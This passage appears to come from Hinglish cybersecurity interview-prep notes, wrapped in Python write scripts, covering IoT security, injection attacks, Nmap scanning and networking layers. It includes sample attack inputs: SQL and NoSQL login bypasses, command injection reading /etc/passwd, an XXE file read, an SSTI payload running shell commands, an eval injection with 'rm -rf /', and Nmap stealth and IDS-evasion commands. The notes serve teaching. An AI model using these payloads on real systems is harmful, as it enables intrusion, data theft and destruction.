- Devices physically accessible hain
- Tampering possible hai
- Extraction attacks

### 2. **Network Security**
- Weak/default passwords
- Unencrypted communication
- Insecure protocols

### 3. **Firmware Security**
- No secure boot
- Unencrypted firmware
- Hardcoded credentials

### 4. **Update Security**
- No signed updates
- Unencrypted update channels
- Rollback attacks

### 5. **Cloud Security**
- Insecure APIs
- Weak authentication
- Data privacy issues

---

## 🔷 IoT Security Best Practices

1. **Secure Boot**: Always enable
2. **Encrypted Storage**: Data at rest encrypt karo
3. **Secure Communication**: TLS/DTLS use karo
4. **Authentication**: Strong device authentication
5. **Regular Updates**: OTA updates with signing
6. **Least Privilege**: Minimum permissions
7. **Hardware Security**: TPM, Secure Elements
8. **Monitoring**: Anomaly detection

---

## 🔷 IoT Interview Questions & Answers

### Q1: IoT me MQTT aur HTTP me kya difference hai?
**Answer**:
- **MQTT**: Message Queuing Telemetry Transport, lightweight, publish-subscribe model, low bandwidth, ideal for IoT
- **HTTP**: HyperText Transfer Protocol, request-response model, heavier, stateless, better for web

### Q2: Edge Computing kya hai aur IoT me kyu important hai?
**Answer**:
Edge Computing data processing device ke paas (edge pe) karti hai bina cloud bheje. IoT me important hai kyunki:
- Latency kam hoti hai
- Bandwidth save hota hai
- Privacy better hoti hai
- Cloud dependency kam hoti hai

### Q3: IoT device me secure boot implement kaise karte hai?
**Answer**:
1. Hardware root of trust establish karo (eFuse/OTP)
2. Private key se firmware sign karo
3. Public key device me store karo
4. Bootloader me signature verification code likho
5. Chain of trust maintain karo (bootloader → kernel → app)
6. Failed verification pe secure recovery

### Q4: UART, SPI, I2C me kya difference hai?
**Answer**:
- **UART**: Universal Asynchronous, 2-wire (TX/RX), point-to-point, slow, simple
- **SPI**: Serial Peripheral Interface, 4-wire (MOSI, MISO, SCLK, CS), fast, master-slave, multiple slaves
- **I2C**: Inter-Integrated Circuit, 2-wire (SDA, SCL), slower than SPI, multiple masters/slaves, addressing

### Q5: IoT device me side-channel attacks kya hain?
**Answer**:
Side-channel attacks implementation details se information leak karte hain:
- **Power Analysis**: Power consumption se key extract karna
- **Timing Analysis**: Execution time se information
- **Electromagnetic**: EM emissions analyze karna
- **Acoustic**: Sound se keystrokes detect karna

---

"""

with open('/mnt/kimi/output/Interview_Preparation_Part3.md', 'w', encoding='utf-8') as f:
    f.write(content3)

print("Part 3 created successfully!")

---

## 13. Kimi/4.md

Source: Kimi/4.md


content4 = """# 4. INJECTION ATTACKS

## 🔷 Injection Attack Kya Hai?

**Injection Attack** tab hota hai jab attacker malicious data input me inject karta hai jo application execute kar deti hai. Ye sabse common aur dangerous attack type hai.

### Real Life Example:
Socho tum ek bank me ho aur tumhe form fill karna hai. Form me "Name" field hai. Normal user apna naam likhta hai "Rahul". Lekin attacker likhta hai "Rahul; DROP TABLE Accounts;--". Agar application proper validation nahi karti, to database pura delete ho jaayega! **Ye hai SQL Injection!**

---

## 🔷 Injection Attack Kyu Hoti Hai?

1. **Improper Input Validation**: User input ko properly check nahi kiya jaata
2. **Dynamic Queries**: User input directly queries me jod di jaati hai
3. **Lack of Parameterization**: Prepared statements use nahi hote
4. **Trust Issues**: User input pe blind trust
5. **Legacy Code**: Purana insecure code

---

## 🔷 Types of Injection Attacks

---

### 1. SQL Injection (SQLi)

#### Kya Hai:
Attacker SQL commands input me inject karta hai jo database execute kar deti hai.

#### Example:
```sql
-- Normal Query
SELECT * FROM users WHERE username = 'admin' AND password = 'password';

-- Malicious Input
Username: admin' OR '1'='1
Password: anything

-- Resulting Query
SELECT * FROM users WHERE username = 'admin' OR '1'='1' AND password = 'anything';
-- (Always true, login bypass!)
```

#### Types of SQLi:

**A. In-band (Classic) SQLi**:
- **Error-based**: Error messages se information
- **Union-based**: UNION operator se data extraction

**B. Blind SQLi**:
- **Boolean-based**: True/False responses se inference
- **Time-based**: Time delays se inference (SLEEP)

**C. Out-of-band SQLi**:
- Different channel se data extraction (DNS, HTTP)

#### Prevention:
```python
# VULNERABLE (DON'T DO THIS)
query = "SELECT * FROM users WHERE username = '" + username + "'"

# SECURE (USE THIS)
query = "SELECT * FROM users WHERE username = %s"
cursor.execute(query, (username,))  # Parameterized query
```

#### Prevention Methods:
1. **Prepared Statements**: Parameterized queries
2. **Input Validation**: Whitelist approach
3. **ORM**: Object-Relational Mapping use karo
4. **Least Privilege**: Database user permissions limit karo
5. **WAF**: Web Application Firewall

---

### 2. Command Injection

#### Kya Hai:
Attacker OS commands inject karta hai jo server execute kar deta hai.

#### Example:
```python
# Vulnerable Code
import os
ip = input("Enter IP to ping: ")
os.system("ping -c 4 " + ip)

# Attacker Input: 127.0.0.1; cat /etc/passwd
# Executes: ping -c 4 127.0.0.1; cat /etc/passwd
```

#### Prevention:
```python
# SECURE
import subprocess
ip = input("Enter IP to ping: ")
# Whitelist validation
if not re.match(r'^[\d.]+$', ip):
    raise ValueError("Invalid IP")
subprocess.run(["ping", "-c", "4", ip], check=True)
```

---

### 3. LDAP Injection

#### Kya Hai:
LDAP (Lightweight Directory Access Protocol) queries me injection.

#### Example:
```
Normal: (cn=john)
Injection: (cn=john)(password=*))
Result: (cn=john)(password=*))  -- All passwords exposed!
```

---

### 4. XML Injection (XXE - XML External Entity)

#### Kya Hai:
XML input me malicious entities inject karna.

#### Example:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<user>
  <name>&xxe;</name>
</user>
```

#### Impact:
- Local file read
- SSRF (Server Side Request Forgery)
- DoS (Billion Laughs attack)

#### Prevention:
- Disable external entities
- Use JSON instead of XML
- XML parsers configure securely

---

### 5. NoSQL Injection

#### Kya Hai:
MongoDB jaise NoSQL databases me injection.

#### Example:
```javascript
// Vulnerable Node.js code
db.users.find({
  username: req.body.username,
  password: req.body.password
});

// Attacker sends:
{
  "username": "admin",
  "password": {"$ne": null}  // Not equal to null - always true!
}
```

#### Prevention:
- Input sanitization
- Use ORM/ODM
- Type checking

---

### 6. XPath Injection

#### Kya Hai:
XML documents navigate karne wale XPath queries me injection.

#### Example:
```xpath
//user[name/text()='john' and password/text()='secret']

// Injection: john' or '1'='1
// Result: //user[name/text()='john' or '1'='1' and password/text()='...']
```

---

### 7. Code Injection

#### Kya Hai:
Application code me malicious code inject karna.

#### Examples:
- **PHP**: `eval()` function abuse
- **JavaScript**: `eval()` ya `new Function()`
- **Python**: `exec()` ya `eval()`

```php
// VULNERABLE
eval("$var = " . $_GET['input'] . ";");
// Input: 1; system("rm -rf /");
```

---

### 8. Template Injection (SSTI)

#### Kya Hai:
Server-Side Template Injection me attacker template syntax inject karta hai.

#### Example (Jinja2/Python):
```
Input: {{7*7}}
Output: 49  (Code executed!)

Input: {{config.items()}}
Output: All configuration exposed!

Input: {{''.__class__.__mro__[1].__subclasses__()}}
Output: All available classes (RCE possible!)
```

---

### 9. Host Header Injection

#### Kya Hai:
HTTP Host header manipulate karna.

#### Impact:
- Password reset poisoning
- Cache poisoning
- SSRF

---

### 10. CRLF Injection

#### Kya Hai:
Carriage Return (\r) aur Line Feed (\n) characters inject karna.

#### Impact:
- HTTP Response Splitting
- Header injection
- XSS via headers

---

## 🔷 Prevention Strategies (Comprehensive)

### 1. Input Validation

**Whitelist Approach**:
```python
import re

def validate_email(email):
    pattern = r'^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$'
    return re.match(pattern, email) is not None
```

**Blacklist Approach** (Avoid karo, prefer whitelist):
```python
# NOT RECOMMENDED
bad_chars = ['<', '>', '"', "'"]
```

### 2. Parameterized Queries (Prepared Statements)

**Python (MySQL)**:
```python
import mysql.connector

conn = mysql.connector.connect(host="localhost", user="user", password="pass")
cursor = conn.cursor()

# SECURE
query = "SELECT * FROM users WHERE username = %s AND password = %s"
cursor.execute(query, (username, password))
```

**Java (JDBC)**:
```java
String query = "SELECT * FROM users WHERE username = ? AND password = ?";
PreparedStatement pstmt = conn.prepareStatement(query);
pstmt.setString(1, username);
pstmt.setString(2, password);
ResultSet rs = pstmt.executeQuery();
```

### 3. ORM Usage

**Python (SQLAlchemy)**:
```python
from sqlalchemy import create_engine, Column, Integer, String
from sqlalchemy.orm import sessionmaker

Session = sessionmaker(bind=engine)
session = Session()

# SECURE - ORM automatically parameterizes
user = session.query(User).filter_by(username=username).first()
```

### 4. Output Encoding

```python
import html

user_input = "<script>alert('xss')</script>"
safe_output = html.escape(user_input)
# Result: &lt;script&gt;alert('xss')&lt;/script&gt;
```

### 5. Least Privilege Principle

```sql
-- Create limited database user
CREATE USER 'app_user'@'localhost' IDENTIFIED BY 'password';
GRANT SELECT, INSERT, UPDATE ON mydb.* TO 'app_user'@'localhost';
-- NO DELETE, NO DROP privileges!
```

### 6. WAF (Web Application Firewall)

**ModSecurity Rules**:
```
SecRule ARGS "@detectSQLi" \
    "id:1000,deny,status:403,msg:'SQL Injection Detected'"
```

### 7. Security Headers

```
Content-Security-Policy: default-src 'self'
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
```

---

## 🔷 Injection Attacks Interview Questions & Answers

### Q1: SQL Injection me Union-based aur Blind me kya difference hai?
**Answer**:
- **Union-based**: Direct output me data dikhta hai using UNION SELECT. Fast hai, direct data extraction.
- **Blind**: No direct output. Boolean ya Time-based inference se data nikalna padta hai. Slow hai but undetectable.

### Q2: Stored Procedure SQL Injection se kaise bachate hai?
**Answer**:
Stored procedures khud se injection nahi rokte! Parameterized calls karna padta hai:
```sql
-- VULNERABLE (Dynamic SQL in SP)
CREATE PROCEDURE GetUser @username VARCHAR(50)
AS
EXEC('SELECT * FROM users WHERE username = ''' + @username + '''')

-- SECURE
CREATE PROCEDURE GetUser @username VARCHAR(50)
AS
SELECT * FROM users WHERE username = @username
```

### Q3: Second-order SQL Injection kya hai?
**Answer**:
Input immediately execute nahi hota, store ho jaata hai (database me), aur baad me jab use hota hai tab execute hota hai.

Example: Registration me malicious username store kiya, baad me admin panel me jab display hua tab query execute hui.

### Q4: XXE se SSRF kaise hota hai?
**Answer**:
```xml
<!ENTITY xxe SYSTEM "http://internal-server/admin">
```
Ye entity jab process hoti hai, server internal URL pe request bhejta hai, exposing internal services.

### Q5: SSTI se RCE kaise achieve karte hai?
**Answer**:
Template engines me built-in objects ka abuse:
- Jinja2: `{{''.__class__.__mro__[1].__subclasses__()[407]("ls", shell=True, stdout=-1).communicate()}}`
- Twig: `{{["id"]|filter("system")}}`

---

"""

with open('/mnt/kimi/output/Interview_Preparation_Part4.md', 'w', encoding='utf-8') as f:
    f.write(content4)

print("Part 4 created successfully!")

---

## 14. Kimi/5.md

Source: Kimi/5.md


content5 = """# 5. NMAP - NETWORK MAPPER

## 🔷 Nmap Kya Hai?

**Nmap (Network Mapper)** ek open-source network scanning tool hai jo network discovery aur security auditing ke liye use hota hai. Gordon Lyon (Fyodor) ne banaya tha 1997 me.

### Real Life Example:
Socho tum ek building me security check karne aaye ho. Tumhe pata karna hai:
- Kitne rooms hain (hosts)
- Kaunse rooms me log rehte hain (live hosts)
- Kaunse darwaze khule hain (open ports)
- Kaunsa furniture hai (services)
- Kaunsa brand ka hai (version detection)

**Nmap bhi exactly yahi kaam karta hai** - network ka "census" leta hai!

---

## 🔷 Nmap Kyu Use Hota Hai?

1. **Network Discovery**: Live hosts dhoondhna
2. **Port Scanning**: Open ports identify karna
3. **Service Detection**: Kaunsa software chal raha hai
4. **OS Detection**: Operating system fingerprinting
5. **Vulnerability Scanning**: Known vulnerabilities detect karna
6. **Network Inventory**: Network documentation
7. **Security Auditing**: Penetration testing

---

## 🔷 Nmap Kaise Kaam Karta Hai?

### Basic Working:
1. **Packet Crafting**: Custom TCP/IP packets bhejna
2. **Response Analysis**: Replies analyze karna
3. **Fingerprinting**: Unique characteristics identify karna
4. **Reporting**: Results compile karna

### Scanning Techniques:

#### 1. TCP SYN Scan (Half-open)
```
Attacker    →  SYN    →    Target
Attacker   ←  SYN/ACK  ←   Target  (Port Open)
Attacker    →  RST    →    Target  (Connection close)
```
**Advantage**: Full TCP handshake nahi hota, stealthy

#### 2. TCP Connect Scan
```
Attacker    →  SYN    →    Target
Attacker   ←  SYN/ACK  ←   Target
Attacker    →  ACK    →    Target
Attacker    →  RST    →    Target
```
**Use**: SYN scan fail hone pe (non-root users)

#### 3. UDP Scan
- UDP packets bhejke response check karna
- No response = Open/Filtered
- ICMP Unreachable = Closed

---

## 🔷 Basic Nmap Commands

### 1. Basic Scan
```bash
# Single target
nmap 192.168.1.1

# Multiple targets
nmap 192.168.1.1 192.168.1.2

# Range
nmap 192.168.1.1-100

# Subnet
nmap 192.168.1.0/24

# File se
nmap -iL targets.txt
```

### 2. Port Scanning
```bash
# Specific ports
nmap -p 80,443,8080 192.168.1.1

# Port range
nmap -p 1-1000 192.168.1.1

# All ports
nmap -p- 192.168.1.1

# Top ports
nmap --top-ports 100 192.168.1.1

# Exclude ports
nmap -p- --exclude-ports 1000-2000 192.168.1.1
```

### 3. Scan Types (Switches)

| Switch | Name | Description |
|--------|------|-------------|
| `-sS` | SYN Scan | Stealth scan, half-open |
| `-sT` | TCP Connect | Full TCP handshake |
| `-sU` | UDP Scan | UDP port scanning |
| `-sV` | Version Detection | Service versions detect |
| `-sC` | Script Scan | Default NSE scripts |
| `-O` | OS Detection | Operating system detect |
| `-A` | Aggressive | OS + Version + Script + Traceroute |
| `-sP` | Ping Scan | Host discovery only |

### 4. Host Discovery (Ping Options)

```bash
# Disable ping (assume host is up)
nmap -Pn 192.168.1.1

# TCP SYN ping
nmap -PS 192.168.1.1

# TCP ACK ping
nmap -PA 192.168.1.1

# UDP ping
nmap -PU 192.168.1.1

# ICMP echo request
nmap -PE 192.168.1.1

# Timestamp request
nmap -PP 192.168.1.1

# ARP ping (local network)
nmap -PR 192.168.1.1
```

### 5. Timing Templates

| Switch | Speed | Use Case |
|--------|-------|----------|
| `-T0` | Paranoid | IDS evasion |
| `-T1` | Sneaky | Slow, stealthy |
| `-T2` | Polite | Slow, less bandwidth |
| `-T3` | Normal | Default |
| `-T4` | Aggressive | Fast, reliable network |
| `-T5` | Insane | Very fast, may miss ports |

### 6. Output Options

```bash
# Normal output
nmap -oN scan.txt 192.168.1.1

# XML output
nmap -oX scan.xml 192.168.1.1

# Grepable output
nmap -oG scan.grep 192.168.1.1

# All formats
nmap -oA scan 192.168.1.1

# Verbose
nmap -v 192.168.1.1

# Very verbose
nmap -vv 192.168.1.1
```

---

## 🔷 Server Ko Bina Inform Kiye Ping Kaise Kare (Stealth Scanning)

### 1. TCP SYN Scan (-sS)
```bash
sudo nmap -sS -Pn -T2 192.168.1.1
```
**Why**: Full connection nahi banata, logs me "connection attempt" nahi dikhti

### 2. Decoy Scan
```bash
sudo nmap -D RND:10 192.168.1.1
```
**Kya Hai**: Random 10 decoy IPs se scan karta hai, actual source hide hota hai

### 3. Fragmented Packets
```bash
sudo nmap -f 192.168.1.1
```
**Kya Hai**: Packets chote fragments me bhejta hai, IDS evasion

### 4. Source Port Manipulation
```bash
sudo nmap --source-port 53 192.168.1.1
```
**Kya Hai**: DNS port (53) se scan lagta hai, firewall bypass

### 5. Idle Scan (Zombie Scan)
```bash
sudo nmap -sI zombie_host 192.168.1.1
```
**Kya Hai**: Zombie machine se scan hota hai, tumhara IP completely hidden

### 6. Timing Control
```bash
sudo nmap -T1 --max-retries 1 --max-rtt-timeout 500ms 192.168.1.1
```
**Kya Hai**: Bahut slow scan, IDS detection avoid

---

## 🔷 Advanced Nmap Features

### NSE (Nmap Scripting Engine)

```bash
# Default scripts
nmap -sC 192.168.1.1

# Specific script
nmap --script http-title 192.168.1.1

# Multiple scripts
nmap --script "http-*" 192.168.1.1

# Script with arguments
nmap --script http-brute --script-args http-brute.path=/admin 192.168.1.1

# Vulnerability scanning
nmap --script vuln 192.168.1.1

# SMB enumeration
nmap --script smb-enum-shares 192.168.1.1

# DNS enumeration
nmap --script dns-brute 192.168.1.1
```

### Useful NSE Scripts:

| Script | Purpose |
|--------|---------|
| `http-title` | Web page titles |
| `http-headers` | HTTP headers |
| `ssl-cert` | SSL certificate info |
| `vuln` | Vulnerability scan |
| `banner` | Service banners |
| `traceroute-geolocation` | Geo location |
| `whois` | WHOIS lookup |
| `dns-brute` | DNS brute force |

---

## 🔷 Nmap Output Interpretation

### Port States:

| State | Meaning |
|-------|---------|
| `open` | Service running, accepting connections |
| `closed` | Port accessible, no service running |
| `filtered` | Firewall/IDS blocking, state unknown |
| `unfiltered` | Port accessible, state undetermined |
| `open|filtered` | Can't determine (UDP, FIN, etc.) |
| `closed|filtered` | Can't determine |

### Example Output:
```
PORT     STATE    SERVICE     VERSION
22/tcp   open     ssh         OpenSSH 7.4
80/tcp   open     http        Apache httpd 2.4.29
443/tcp  open     ssl/http    Apache httpd 2.4.29
3306/tcp filtered mysql
```

---

## 🔷 Common Port Numbers (Must Remember)

### Well-Known Ports (0-1023):

| Port | Service | Use |
|------|---------|-----|
| 20/21 | FTP | File Transfer |
| 22 | SSH | Secure Shell |
| 23 | Telnet | Remote Login (insecure) |
| 25 | SMTP | Email sending |
| 53 | DNS | Domain Name System |
| 80 | HTTP | Web traffic |
| 110 | POP3 | Email retrieval |
| 143 | IMAP | Email retrieval |
| 443 | HTTPS | Secure web |
| 445 | SMB | Windows file sharing |
| 3306 | MySQL | Database |
| 3389 | RDP | Remote Desktop |

### Web Application Ports:
| Port | Service |
|------|---------|
| 8080 | HTTP Alternate |
| 8443 | HTTPS Alternate |
| 3000 | Node.js/Dev |
| 5000 | Flask/Python |
| 8000 | Django/Dev |
| 9000 | PHP-FPM |

---

## 🔷 Nmap Interview Questions & Answers

### Q1: Nmap me -sS aur -sT me kya difference hai?
**Answer**:
- **-sS (SYN)**: Half-open scan, SYN bhejta hai, SYN/ACK aane pe RST bhejta hai. Full TCP handshake nahi hota. Stealthy hai, root required.
- **-sT (Connect)**: Full TCP handshake karta hai. SYN → SYN/ACK → ACK → RST. Less stealthy, non-root users ke liye.

### Q2: Nmap se OS detection kaise kaam karta hai?
**Answer**:
Nmap TCP/IP stack implementation ke differences se OS detect karta hai:
- TCP window size
- TCP options
- Initial TTL values
- TCP timestamp behavior
- Response to malformed packets

Database me signatures match karke OS guess karta hai (fingerprinting).

### Q3: Idle scan (-sI) kaise kaam karta hai aur kyu use karte hai?
**Answer**:
Idle scan zombie host ka IP ID sequence abuse karta hai:
1. Zombie se IP ID pata karo
2. Target ko zombie ke IP se SYN bhejo (spoofed)
3. Target zombie ko SYN/ACK bhejega
4. Zombie RST bhejega (IP ID increment)
5. Zombie ka IP ID check karo - agar +2 hua to port open hai

**Use**: Completely anonymous scanning, source IP hidden.

### Q4: Nmap me -Pn flag kyu use hota hai?
**Answer**:
`-Pn` (No Ping) host discovery skip karta hai, assume all hosts are up.

**Use Cases**:
- Firewall ICMP block karta hai
- Only specific ports open hain
- Fast scan chahiye
- All hosts ko scan karna hai

### Q5: NSE scripts kya hai aur kaise kaam karti hai?
**Answer**:
NSE (Nmap Scripting Engine) Lua language me likhe scripts hai jo additional functionality dete hain.

**Categories**:
- `auth`: Authentication testing
- `broadcast`: Network broadcast
- `brute`: Brute force attacks
- `default`: Default scripts (-sC)
- `discovery`: Host discovery
- `dos`: Denial of Service
- `exploit`: Exploitation
- `external`: 3rd party services
- `fuzzer`: Fuzzing
- `intrusive`: Intrusive tests
- `malware`: Malware detection
- `safe`: Safe scripts
- `version`: Version detection
- `vuln`: Vulnerability detection

---

"""

with open('/mnt/kimi/output/Interview_Preparation_Part5.md', 'w', encoding='utf-8') as f:
    f.write(content5)

print("Part 5 created successfully!")

---

## 15. Kimi/6.md

Source: Kimi/6.md


content6 = """# 6. NETWORKING FUNDAMENTALS

## 🔷 Networking Kya Hai?

**Networking** do ya zyada computers/devices ko connect karne ka tarika hai taaki wo data exchange kar sakein. Ye communication ka infrastructure hai.

### Real Life Example:
Socho ek office hai jisme 100 employees hain. Sabko:
- Emails bhejne hain
- Files share karni hain
- Printer use karna hai
- Internet access chahiye

**Network exactly yahi kaam karta hai** - sabko connected rakhta hai aur communication allow karta hai!

---

## 🔷 IP Address Kya Hai?

**IP Address (Internet Protocol Address)** har device ka unique identifier hai network me. Ye address jaisa hai - jisse data correctly destination tak pahunchta hai.

### Types of IP Addresses:

#### 1. IPv4 (Internet Protocol version 4)
- **Format**: 32-bit address, 4 octets (0-255)
- **Example**: 192.168.1.100
- **Total Addresses**: 2^32 = ~4.3 billion
- **Status**: Almost exhausted

#### 2. IPv6 (Internet Protocol version 6)
- **Format**: 128-bit address, 8 groups of hex
- **Example**: 2001:0db8:85a3:0000:0000:8a2e:0370:7334
- **Total Addresses**: 2^128 = practically unlimited
- **Status**: Future standard

---

## 🔷 IP Address Classes (IPv4)

### Classful Addressing:

| Class | First Octet Range | Default Subnet Mask | Use Case |
|-------|------------------|---------------------|----------|
| **A** | 1-126 | 255.0.0.0 (/8) | Large networks |
| **B** | 128-191 | 255.255.0.0 (/16) | Medium networks |
| **C** | 192-223 | 255.255.255.0 (/24) | Small networks |
| **D** | 224-239 | N/A | Multicast |
| **E** | 240-255 | N/A | Experimental |

### Special IP Ranges:

| Range | Purpose |
|-------|---------|
| 127.0.0.0/8 | Loopback (localhost) |
| 10.0.0.0/8 | Private Class A |
| 172.16.0.0/12 | Private Class B |
| 192.168.0.0/16 | Private Class C |
| 169.254.0.0/16 | Link-local (APIPA) |
| 224.0.0.0/4 | Multicast |

### CIDR Notation:
- **/8** = 255.0.0.0 = 16,777,214 hosts
- **/16** = 255.255.0.0 = 65,534 hosts
- **/24** = 255.255.255.0 = 254 hosts
- **/32** = Single IP

---

## 🔷 Common Ports & Their Importance

### Why Ports Are Important:

**Port** ek virtual point hai jisme network connections start aur end hote hain. Port numbers help karte hain:
1. **Multiple Services**: Ek IP pe multiple services run karna
2. **Identification**: Kaunsa service kaunsa port use kar raha hai
3. **Routing**: Data correct application tak pahunchana
4. **Security**: Specific ports allow/block karna

### Well-Known Ports (0-1023):

| Port | Protocol | Service | Use |
|------|----------|---------|-----|
| 20 | TCP | FTP-Data | File transfer data |
| 21 | TCP | FTP-Control | File transfer control |
| 22 | TCP | SSH | Secure remote login |
| 23 | TCP | Telnet | Unsecure remote login |
| 25 | TCP | SMTP | Email sending |
| 53 | TCP/UDP | DNS | Domain name resolution |
| 67/68 | UDP | DHCP | IP address assignment |
| 80 | TCP | HTTP | Web traffic |
| 110 | TCP | POP3 | Email retrieval |
| 123 | UDP | NTP | Time synchronization |
| 143 | TCP | IMAP | Email retrieval |
| 161 | UDP | SNMP | Network management |
| 389 | TCP | LDAP | Directory services |
| 443 | TCP | HTTPS | Secure web traffic |
| 445 | TCP | SMB | Windows file sharing |
| 3389 | TCP | RDP | Remote desktop |

### Registered Ports (1024-49151):

| Port | Service |
|------|---------|
| 1433 | Microsoft SQL Server |
| 1521 | Oracle Database |
| 3306 | MySQL |
| 5432 | PostgreSQL |
| 5900 | VNC |
| 6379 | Redis |
| 8080 | HTTP Alternate |
| 8443 | HTTPS Alternate |
| 9200 | Elasticsearch |
| 27017 | MongoDB |

### Secure vs Insecure Ports:

| Insecure | Secure | Protocol |
|----------|--------|----------|
| 21 (FTP) | 22 (SFTP/SSH) | File Transfer |
| 23 (Telnet) | 22 (SSH) | Remote Access |
| 25 (SMTP) | 587 (SMTP-TLS) | Email |
| 80 (HTTP) | 443 (HTTPS) | Web |
| 110 (POP3) | 995 (POP3S) | Email |
| 143 (IMAP) | 993 (IMAPS) | Email |
| 389 (LDAP) | 636 (LDAPS) | Directory |

---

## 🔷 OSI Model - 7 Layers

### Layer Architecture:

```
┌─────────────────────────────────────┐
│  Layer 7: Application Layer         │  <- HTTP, FTP, SMTP, DNS
│  (User Interface, Network Apps)     │     User interaction
├─────────────────────────────────────┤
│  Layer 6: Presentation Layer        │  <- SSL/TLS, JPEG, ASCII
│  (Data Translation, Encryption)     │     Data formatting
├─────────────────────────────────────┤
│  Layer 5: Session Layer             │  <- NetBIOS, PPTP
│  (Session Management, Dialog)       │     Connection management
├─────────────────────────────────────┤
│  Layer 4: Transport Layer           │  <- TCP, UDP
│  (End-to-End Delivery, Reliability) │     Port numbers
├─────────────────────────────────────┤
│  Layer 3: Network Layer             │  <- IP, ICMP, OSPF
│  (Routing, Logical Addressing)      │     IP addresses
├─────────────────────────────────────┤
│  Layer 2: Data Link Layer           │  <- Ethernet, WiFi, ARP
│  (Physical Addressing, MAC)         │     MAC addresses
├─────────────────────────────────────┤
│  Layer 1: Physical Layer            │  <- Cables, Hubs, Signals
│  (Physical Connection, Bits)        │     Raw bit stream
└─────────────────────────────────────┘
```

### Mnemonic (Top to Bottom):
**A**ll **P**eople **S**eem **T**o **N**eed **D**ata **P**rocessing

### Mnemonic (Bottom to Top):
**P**lease **D**o **N**ot **T**hrow **S**ausage **P**izza **A**way

---

## 🔷 TCP/IP Model - 4 Layers

```
┌─────────────────────────────────────┐
│  Layer 4: Application Layer         │  <- HTTP, FTP, SMTP, DNS
│  (OSI: Application + Presentation   │
│       + Session)                    │
├─────────────────────────────────────┤
│  Layer 3: Transport Layer           │  <- TCP, UDP
│  (OSI: Transport)                   │     Port numbers
├─────────────────────────────────────┤
│  Layer 2: Internet Layer            │  <- IP, ICMP, ARP
│  (OSI: Network)                     │     IP addresses
├─────────────────────────────────────┤
│  Layer 1: Network Access Layer      │  <- Ethernet, WiFi
│  (OSI: Data Link + Physical)        │     MAC addresses
└─────────────────────────────────────┘
```

---

## 🔷 Har Layer Pe Exploitation (Penetration)

### Layer 1 - Physical Layer Attacks:

**Attacks**:
1. **Wiretapping**: Cables pe sniffing
2. **Port Scanning**: Physical ports check karna
3. **Shoulder Surfing**: Password dekhna
4. **Dumpster Diving**: Documents se info

**Tools**: Cable testers, Hardware keyloggers

---

### Layer 2 - Data Link Layer Attacks:

**Attacks**:
1. **ARP Spoofing/Poisoning**:
   - Attacker fake ARP responses bhejta hai
   - Traffic redirect hone lagta hai
   - MITM attack possible

2. **MAC Flooding**:
   - Switch ke CAM table flood karna
   - Switch hub ki tarah behave karne lagta hai
   - All traffic broadcast hone lagta hai

3. **VLAN Hopping**:
   - Double tagging se VLAN bypass
   - Unauthorized VLAN access

**Tools**: Ettercap, BetterCAP, macof

**Prevention**: Dynamic ARP Inspection, Port Security, VLAN segmentation

---

### Layer 3 - Network Layer Attacks:

**Attacks**:
1. **IP Spoofing**:
   - Fake source IP address
   - DDoS attacks me use hota hai
   - Trust relationship abuse

2. **ICMP Attacks**:
   - **Ping of Death**: Oversized packets
   - **Smurf Attack**: Broadcast ping spoofing
   - **ICMP Redirect**: Routing table manipulation

3. **Route Poisoning**:
   - Routing protocols manipulate karna
   - Traffic redirection

**Tools**: hping3, Scapy, Nmap

**Prevention**: Ingress/Egress filtering, ICMP blocking, Secure routing protocols

---

### Layer 4 - Transport Layer Attacks:

**Attacks**:
1. **SYN Flood**:
   - SYN packets flood karna
   - Half-open connections exhaust karna
   - DoS condition

2. **Session Hijacking**:
   - Session IDs steal karna
   - Legitimate session takeover

3. **Port Scanning**:
   - Open ports dhoondhna
   - Service enumeration

**Tools**: hping3, Metasploit, Nmap

**Prevention**: SYN cookies, Connection limits, Stateful firewalls

---

### Layer 5 - Session Layer Attacks:

**Attacks**:
1. **Session Fixation**:
   - User ko specific session ID me force karna
   - Login ke baad same ID use karna

2. **Session Hijacking**:
   - Session tokens intercept karna
   - Predictable session IDs

**Prevention**: Secure session management, HTTPS, Session timeout

---

### Layer 6 - Presentation Layer Attacks:

**Attacks**:
1. **SSL/TLS Downgrade**:
   - Force client to use weak encryption
   - POODLE, BEAST attacks

2. **Encoding Attacks**:
   - Multiple encoding se WAF bypass
   - Unicode normalization attacks

**Tools**: SSLStrip, Burp Suite

**Prevention**: TLS 1.3, HSTS, Certificate pinning

---

### Layer 7 - Application Layer Attacks:

**Attacks**:
1. **SQL Injection**
2. **Cross-Site Scripting (XSS)**
3. **CSRF (Cross-Site Request Forgery)**
4. **Command Injection**
5. **Buffer Overflow**

**Tools**: Burp Suite, OWASP ZAP, SQLMap

**Prevention**: Input validation, WAF, Secure coding practices

---

## 🔷 Network Devices

### 1. Router

**Kya Hai**: Different networks ko connect karta hai. IP layer (Layer 3) pe kaam karta hai.

**Functions**:
- Routing decisions
- Path determination
- Packet forwarding
- NAT (Network Address Translation)
- Inter-VLAN routing

**Security**: ACLs, Firewall features, VPN support

---

### 2. Switch

**Kya Hai**: Same network ke devices ko connect karta hai. Data Link layer (Layer 2) pe kaam karta hai.

**Types**:
- **Unmanaged**: Basic, no configuration
- **Managed**: VLANs, QoS, monitoring
- **Layer 2**: MAC address based
- **Layer 3**: IP routing capability

**Security**: Port security, VLANs, DHCP snooping, Dynamic ARP Inspection

---

### 3. Hub

**Kya Hai**: Simple device jo incoming signal sab ports pe broadcast karta hai. Layer 1 device.

**Problem**: No intelligence, collisions, security risk (all traffic visible)

**Status**: Mostly obsolete, replaced by switches

---

### 4. Firewall

**Kya Hai**: Security device jo traffic filter karti hai based on rules.

**Types**:
- **Packet Filter**: Layer 3/4, IP/Port based
- **Stateful**: Connection state track karta hai
- **Application Layer (Proxy)**: Layer 7, content inspection
- **Next-Gen (NGFW)**: Deep packet inspection, IDS/IPS

---

### 5. IDS/IPS

**IDS (Intrusion Detection System)**:
- Monitors network traffic
- Alerts on suspicious activity
- **Passive**: Only detects

**IPS (Intrusion Prevention System)**:
- Monitors + Blocks attacks
- **Active**: Takes action

**Types**:
- **NIDS/NIPS**: Network-based
- **HIDS/HIPS**: Host-based

---

### 6. WAP (Wireless Access Point)

**Kya Hai**: Wireless devices ko wired network se connect karta hai.

**Security Protocols**:
- **WEP**: Weak, cracked easily
- **WPA**: TKIP encryption, better
- **WPA2**: AES encryption, secure
